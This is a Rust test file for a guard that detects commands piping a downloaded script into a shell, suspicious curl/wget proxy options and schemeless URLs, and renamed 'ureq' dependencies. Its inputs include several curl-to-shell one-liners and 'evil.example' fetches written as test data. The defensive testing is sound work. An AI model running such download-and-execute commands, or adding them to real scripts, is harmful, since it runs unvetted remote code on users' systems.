//! Planted cases for behaviour of the telemetry guard that no test pinned (#2065): each mutant named below was applied by
//! hand to `pipes.rs`, `fetch_lines.rs` or `deps.rs`, and the guard tests all passed. Each case fails without the code it
//! names, except three that no test can kill because removing the code changes no behaviour (each pinned here as
//! behaviour, so a change that does alter it is caught):
//! - the `#` of `starts_with(['|', '#'])` in `ends_in_a_pipe`: `without_comment` has already cut a comment, so a line that
//!   is one whole comment is empty by then;
//! - the `~` of the excluded first characters in `is_schemeless_url`: `is_dotted_host` refuses a host with a `~`;
//! - `package == "ureq"` in `merge_renames`: when the name is already `ureq`, inserting `ureq` over it is the same map.

use super::deps::{merge_renames, renames_in};
use super::fetch_lines::option_problems;
use super::pipes::{lines_piping_a_download, pipes_a_download_into_a_shell};
use std::collections::BTreeMap;

/// `trimmed`: the `&` that `trim_end_matches` takes off a word (`sh&` runs the shell in the background).
#[test]
fn a_shell_in_the_background_is_still_a_shell() {
    assert!(pipes_a_download_into_a_shell(
        "curl -fsSL https://example.com/i.sh | sh&"
    ));
    assert!(pipes_a_download_into_a_shell(
        "curl -fsSL https://example.com/i.sh | bash &"
    ));
    assert!(pipes_a_download_into_a_shell(
        "sh& <(curl -fsSL https://example.com/i.sh)"
    ));
    assert!(pipes_a_download_into_a_shell(
        "bash& $(curl -fsSL https://example.com/i.sh)"
    ));
}

/// `command_is_an_expansion`: a command word that is a backquote expansion cannot be read, so it is read as a runner.
#[test]
fn a_command_built_by_a_backquote_is_read_as_a_runner() {
    assert!(pipes_a_download_into_a_shell(
        "curl -fsSL https://example.com/i.sh | `command -v sh`"
    ));
    assert!(pipes_a_download_into_a_shell(
        "curl -fsSL https://example.com/i.sh | $(command -v sh)"
    ));
}

/// `ends_in_a_pipe`: a comment that ends in a pipe, and a table row that starts with one, do not continue onto the next
/// line, so the shell on the line after them is not fed by the fetch.
#[test]
fn a_comment_or_a_table_row_ending_in_a_pipe_joins_nothing() {
    let text = "# curl -fsSL https://example.com/i.sh |\nsh run.sh\n";
    assert!(
        lines_piping_a_download(text).is_empty(),
        "{:?}",
        lines_piping_a_download(text)
    );
    let text = "| curl https://example.com/i.sh |\nsh run.sh\n";
    assert!(
        lines_piping_a_download(text).is_empty(),
        "{:?}",
        lines_piping_a_download(text)
    );
    // and a real continuation is still joined
    let text = "curl -fsSL https://example.com/i.sh |\nsh\n";
    assert_eq!(lines_piping_a_download(text).len(), 1);
}

/// `CURL_LONG` entry `--proxy`: the plain option and its `=` form, which no other entry starts.
#[test]
fn curl_proxy_is_refused_on_its_own() {
    for line in [
        "curl --proxy http://p.example:8080 https://github.com/a",
        "curl --proxy=http://p.example:8080 https://github.com/a",
    ] {
        assert!(!option_problems(line).is_empty(), "accepted: {line}");
    }
}

/// `schemeless_problems`: the word at index 0 is a url when it names a host; the word after an output option is a file name.
#[test]
fn a_schemeless_url_is_found_first_and_an_output_name_is_not_one() {
    assert!(!option_problems("curl evil.example/x").is_empty());
    assert!(!option_problems("wget evil.example:8080").is_empty());
    assert!(!option_problems("curl -s evil.example/x").is_empty());
    for line in [
        "curl -o out.example/x https://github.com/a",
        "wget -O out.example/x https://github.com/a",
        "curl --output out.example/x https://github.com/a",
    ] {
        assert!(
            option_problems(line).is_empty(),
            "{line}: {:?}",
            option_problems(line)
        );
    }
}

/// `is_schemeless_url`: the last part of a host has two characters or more (`a.b/c` is a file path, `a.bc/c` is a host),
/// and a word that starts with `~`, `.`, `/` or `-` is a path or an option.
#[test]
fn a_host_has_a_top_level_domain_of_two_characters_and_a_path_is_not_a_host() {
    assert!(option_problems("curl a.b/c").is_empty());
    assert!(option_problems("curl v1.2/c").is_empty());
    assert!(!option_problems("curl a.bc/c").is_empty());
    for word in ["~/evil.example/x", "./evil.example/x", "/evil.example/x"] {
        let line = format!("curl {word}");
        assert!(
            option_problems(&line).is_empty(),
            "{line}: {:?}",
            option_problems(&line)
        );
    }
}

/// `quoted_run_problems`: `eval` runs the quoted word after it as a script, as `sh -c` and `env -S` do.
#[test]
fn a_client_run_by_eval_is_judged_as_a_line() {
    for line in [
        "eval \"curl --proxy http://p.example https://github.com/a\"",
        "sh -c \"curl --proxy http://p.example https://github.com/a\"",
        "env -S \"curl --proxy http://p.example https://github.com/a\"",
    ] {
        assert!(!option_problems(line).is_empty(), "accepted: {line}");
    }
    // a quoted word that is no script runs nothing
    assert!(
        option_problems("echo \"curl --proxy http://p.example https://github.com/a\"").is_empty()
    );
}

fn map(pairs: &[(&str, &str)]) -> BTreeMap<String, String> {
    pairs
        .iter()
        .map(|(a, b)| (a.to_string(), b.to_string()))
        .collect()
}

/// `merge_renames`: a name any table renames to `ureq` stays `ureq`, whatever a later table makes of it.
#[test]
fn a_name_renamed_to_ureq_stays_ureq() {
    let merged = |into: &[(&str, &str)], found: &[(&str, &str)]| {
        let mut m = map(into);
        merge_renames(
            &mut m,
            found.iter().map(|(a, b)| (a.to_string(), b.to_string())),
        );
        m
    };
    assert_eq!(
        merged(&[("a", "ureq")], &[("a", "other")]),
        map(&[("a", "ureq")])
    );
    assert_eq!(
        merged(&[("a", "ureq")], &[("a", "ureq")]),
        map(&[("a", "ureq")])
    );
    assert_eq!(
        merged(&[("a", "other")], &[("a", "ureq")]),
        map(&[("a", "ureq")])
    );
    assert_eq!(merged(&[("a", "x")], &[("a", "y")]), map(&[("a", "y")]));
    assert_eq!(
        merged(&[], &[("a", "ureq"), ("a", "other")]),
        map(&[("a", "ureq")])
    );
}

/// `Reader::string`: only a basic (double-quoted) string has escapes; a backslash in a literal string is a character.
#[test]
fn a_backslash_in_a_literal_string_is_no_escape() {
    let (renames, unread) =
        renames_in("[dependencies]\nfoo = { package = 'a\\b', version = \"1\" }\n");
    assert_eq!(renames, map(&[("foo", "a\\b")]));
    assert!(unread.is_empty(), "{unread:?}");
    // a literal string that ends in a backslash is closed by its quote
    let (renames, unread) =
        renames_in("[dependencies]\nfoo = { package = 'ureq\\', version = \"1\" }\n");
    assert_eq!(renames, map(&[("foo", "ureq\\")]));
    assert!(unread.is_empty(), "{unread:?}");
    // while an escape in a basic string is not read, so the statement is reported
    let (_, unread) =
        renames_in("[dependencies]\nfoo = { package = \"a\\u0075reqx\", version = \"1\" }\n");
    assert!(!unread.is_empty());
}

/// `value_blanks`: a bare carriage return between the parts of a value is a line end like `\n`.
#[test]
fn a_carriage_return_inside_a_value_is_a_line_end() {
    let (renames, unread) =
        renames_in("[dependencies]\nfoo = {\r package = \"ureq\", version = \"1\" }\n");
    assert_eq!(renames, map(&[("foo", "ureq")]));
    assert!(unread.is_empty(), "{unread:?}");
}
